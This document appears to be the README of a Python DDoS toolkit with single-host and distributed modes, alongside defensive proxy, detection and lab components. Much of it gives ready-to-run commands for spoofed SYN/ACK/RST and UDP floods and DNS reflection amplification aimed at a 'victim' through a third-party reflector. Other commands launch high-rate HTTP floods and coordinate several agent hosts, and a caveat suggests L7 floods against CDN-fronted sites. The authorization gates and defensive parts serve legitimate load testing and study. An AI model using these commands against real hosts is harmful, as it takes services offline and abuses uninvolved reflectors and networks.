# distributed-denial-of-service

[![Python](https://img.shields.io/badge/python-3.11%2B-blue?logo=python)](https://www.python.org/)
[![Tests](https://img.shields.io/badge/tests-211-brightgreen)](tests/)
[![Coverage](https://img.shields.io/badge/coverage-82%25-brightgreen)](tests/)
[![CI](https://github.com/erkanrzgc/distributed-denial-of-service/actions/workflows/ci.yml/badge.svg)](https://github.com/erkanrzgc/distributed-denial-of-service/actions/workflows/ci.yml)
[![License](https://img.shields.io/badge/license-MIT-blue.svg)](LICENSE)
[![TUI](https://img.shields.io/badge/TUI-Textual-purple?logo=textual)](https://textual.textualize.io/)

**Kernel-packet floods, HTTP load tests, defensive proxies and observer-verified
reports — with authorization boundaries and reproducible measurements.**

> Educational and authorized testing only. See [DISCLAIMER.md](DISCLAIMER.md).

## What this actually is

A single-node tool that can saturate its own uplink and a distributed mode for
multiple hosts. Measured in the included Docker lab:

| Path | Measured on 8 vCPU / isolated bridge |
|---|---|
| UDP flood, 8 workers | ~290k pps sender |
| SYN flood, 8 workers | ~200k pps sender |
| HTTP/1.1 stress, keep-alive | ~26k RPS ceiling; 20k requested → 17.4k, 100% 2xx |
| HTTP/2 stress (TLS) | ~1.3–2.5k RPS |
| Current direct HTTP stress vs Python origin | ~1.5–2.5k RPS, p95 170 ms |

Packet transmission uses `sendmmsg(2)` with pre-built frames and worker
processes. HTTP uses a raw HTTP/1.1 client over uvloop with persistent
connections. There is **no XDP/eBPF path yet**; a single VPS cannot beat its own
NIC or upstream policer, and a large CDN can absorb a single-host flood.

## Quick start

```bash
git clone https://github.com/erkanrzgc/distributed-denial-of-service.git
cd distributed-denial-of-service
python3 -m venv .venv && . .venv/bin/activate
pip install -e '.[dev]'
python3 ddos.py selftest        # permissions, DB, toolchain
python3 ddos.py demo            # self-contained HTTP stress demo
python3 ddos.py                 # TUI
```

Raw L3/L4 vectors need root or a capability. Either run with `sudo`, or grant
the interpreter the capability once:

```bash
sudo setcap cap_net_raw,cap_net_admin=eip "$(readlink -f "$(command -v python3)")"
```

`cap_net_admin` is only needed for firewall manipulation. HTTP stress works
without it.

## Stress a site

```bash
# Safe HTTP load test with assertions and a durable report
python3 ddos.py stress http -t https://staging.example.com \
  -r 200 -c 50 -d 60s --assert-p95 500 --assert-error-rate 1 \
  --allow-public

# Keep-alive request flood / connection churn / HTTP/2
python3 ddos.py stress http -t https://example.com -r 5000 -c 300 -d 30s \
  --allow-public
python3 ddos.py stress http -t https://example.com -r 1000 -c 100 -d 30s \
  --mode connection --allow-public
python3 ddos.py stress http -t https://example.com -r 1000 -c 300 -d 30s \
  --http2 --allow-public

# Export the persisted run
python3 ddos.py report show RUN_ID
python3 ddos.py report export RUN_ID --format html
```

Direct public targets require `--allow-public`; the tool prints resolved
addresses. For repeat use, declare the site in `targets.yaml` instead.

## Live dashboard

`ddos dashboard` opens one screen: enter a URL, start the run, and watch the
sender and the site together.

```bash
# Local/lab target
python3 ddos.py dashboard --target http://127.0.0.1:8000 -r 200 -c 50 -d 30s

# Your own public site (explicit opt-in)
python3 ddos.py dashboard --target https://your-site.example -r 100 -d 20s --allow-public
```

- **Sender panel**: elapsed time, attempted requests, current and average RPS,
  success/error counts, p50/p95/p99, status-code buckets, error types and
  RPS/p95 sparklines.
- **Target panel**: an independent canary request every second shows the
  current HTTP status and latency, a health verdict (`UP` / `SLOW` / `DEGRADED`
  / `DOWN`), the last checks and a latency sparkline. This is the "what is the
  site doing right now" view.
- **Live log**: start plan, five-second summaries, status-code changes, the
  final `passed`/`aborted`/`failed` state and the abort reason.
- **Lab demo** button: starts a local aiohttp origin and fills the URL, so the
  panel works without any external target.

Safety: private/lab addresses run directly. Public targets need
`--allow-public` **and** the in-app authorization switch, and the panel caps
them at 500 RPS, 200 concurrent connections, 120 seconds and 50,000 requests.
Every run still goes through `ScenarioRunner`, so the error-budget and p95
guards can stop it early. The dashboard is a load test plus monitor, not a
"crush any URL" button.

## Packet floods

```bash
# UDP flood (port 53 by default)
sudo python3 ddos.py attack udp-flood -t 203.0.113.10 -p 9999 -r 100000 \
  --threads 8 --allow-public

# Spoofed SYN flood
sudo python3 ddos.py attack syn-flood -t 203.0.113.10 -p 443 -r 100000 \
  --spoof --threads 8 --allow-public

# Stateless TCP ACK / RST floods
sudo python3 ddos.py attack ack-flood -t 203.0.113.10 -p 80 -r 200000 \
  --spoof --threads 8 --allow-public
sudo python3 ddos.py attack rst-flood -t 203.0.113.10 -p 80 -r 200000 \
  --spoof --threads 8 --allow-public

# Real DNS reflection: victim is the spoofed source, reflector receives queries
# --qname appends a random label to a victim-owned suffix
sudo python3 ddos.py attack amplification -t 203.0.113.10 \
  -r 198.51.100.53 --service dns --qname victim.example --rate 50000 --allow-public
```

Packet vectors: SYN, ACK, RST, UDP, ICMP and DNS/NTP/SSDP/memcached reflection.

`--batch` controls `sendmmsg` batch size (0 = auto). `--threads` is worker
processes, not threads. `--source-ip` pins a spoof source.

## Guarded manifests

`targets.yaml` is an authorization boundary: DNS/CIDR allowlists, vectors,
maintenance windows, health canaries, error budgets and hard limits. See
[`targets.example.yaml`](targets.example.yaml).

```bash
python3 ddos.py target validate isolated-lab-web --profile lab
python3 ddos.py target approve site.example --profile production
DDOS_APPROVAL_TOKEN=... python3 ddos.py scenario run http \
  --target site.example --profile production --rate 10 --duration 30s
```

`lab` scenarios run inside the manifest CIDRs. `staging`/`production` require a
reachable observer and a single-use approval. Active L3/L4 and slow scenarios
need an open maintenance window; production HTTP outside maintenance is capped
at 10 RPS.

## Distributed mode

`master` is a control plane; `agent` hosts send the traffic.

```bash
# control node
python3 ddos.py master --port 8090
# each agent (same token)
DDOS_AGENT_TOKEN=... python3 ddos.py agent --master https://control:8090 --id node-1
# from anywhere
DDOS_AGENT_TOKEN=... python3 ddos.py dist run --master https://control:8090 \
  --scenario http -t https://example.com -r 20000 -c 800 -d 30s --agents 3
```

The master splits rate and request budgets, synchronizes the start within 1.5 s,
aggregates counters and broadcasts stop. Tokens are bearer secrets; put the
master behind TLS in production.

## Defense and detection

```bash
python3 ddos.py defend proxy --listen :8080 --backend http://app:3000
python3 ddos.py detect monitor --interface eth0
python3 ddos.py detect alert --webhook-url https://hooks.example/...
```

The reverse proxy evaluates a shared allow/block/throttle/challenge chain (rate
limiter, WAF, data guard, burst shaper, optional proof of work), streams
responses and notifies the observer. Data guard defaults to detect-only;
PII blocking is opt-in with `--data-guard-block`. Detection feeds a windowed
pipeline (anomaly MAD baseline, entropy, fingerprints) into the event bus.

## Reports and observer

Every scenario and stress run is stored in SQLite (`~/.config/ddos-toolkit/runs.sqlite3`,
`DDOS_DB_PATH` to override) with JSON/HTML/CSV export. The target-side observer
correlates packet counts, open connections, defense decisions, false positives
and time-to-detect by run ID. mTLS is required outside the lab.

## Lab

An isolated Docker network with a web target, nginx and HTTP/2 targets, proxy,
observer, TCP/UDP receivers, bounded reflectors, webhook sink and two
distributed agents:

```bash
make lab-up
make lab-smoke
make dist-smoke
make bench
make lab-down
```

See [`lab/README.md`](lab/README.md). Docker's isolation rule drops spoofed
sources outside the bridge subnet, so lab spoof sources are chosen inside it.

## Architecture

```text
attack/       module entry points (CLI/TUI compatibility)
engines/      packet (sendmmsg, raw/UDP sinks) and HTTP/1.1 + h2 engines
core/         config, sessions, safety gate, scenarios, reports, events
defense/      proxy, rate limiter, WAF, data guard, shaper, firewall, PoW
detection/    packet monitor, anomaly, entropy, fingerprint, alerts, pipeline
observer/     target-side mTLS metrics service
distributed/  master and agent control plane
ui/           Textual TUI
bench/        reproducible lab benchmarks
lab/          internal target services
```

Process model: the parent owns the event loop, safety checks and reports;
workers own sockets and pre-built frame pools or keep-alive connections.
Counters live in shared memory; a worker failure finalizes the run.

## Development

```bash
make dev          # editable install + pre-commit
make check        # ruff, mypy, pytest
make bench        # packet/HTTP lab benchmark
python3 -m pytest --cov
```

CI runs ruff, mypy, tests on 3.11–3.13, wheel builds, dependency audit, CodeQL,
Docker build and privileged lab + distributed smoke. Coverage gate is in
`pyproject.toml` and is raised as the suite grows.

## Limits and honest caveats

- Raw throughput depends on NIC, offloads, qdisc and hypervisor. The lab is an
  isolated bridge, not the internet.
- Spoofing can be filtered upstream. Test with `attack ... --dry-run`-style
  low rates first; watch target counters.
- SYN-ACKs to spoofed addresses generate extra return traffic and RSTs; measured
  lab SYN rates include that cost.
- HTTP/2 in Python is TLS/CPU bound and much slower than HTTP/1.1.
- The proxy is HTTP/1.1 only; it is not an HTTP/2 edge.
- Cloudflare/Akamai fronted sites usually absorb L3/L4; use L7 and expect
  challenge pages.
- The observer reads `/proc` counters; it shares the target network namespace.

## License

[MIT](LICENSE) © erkanrzgc
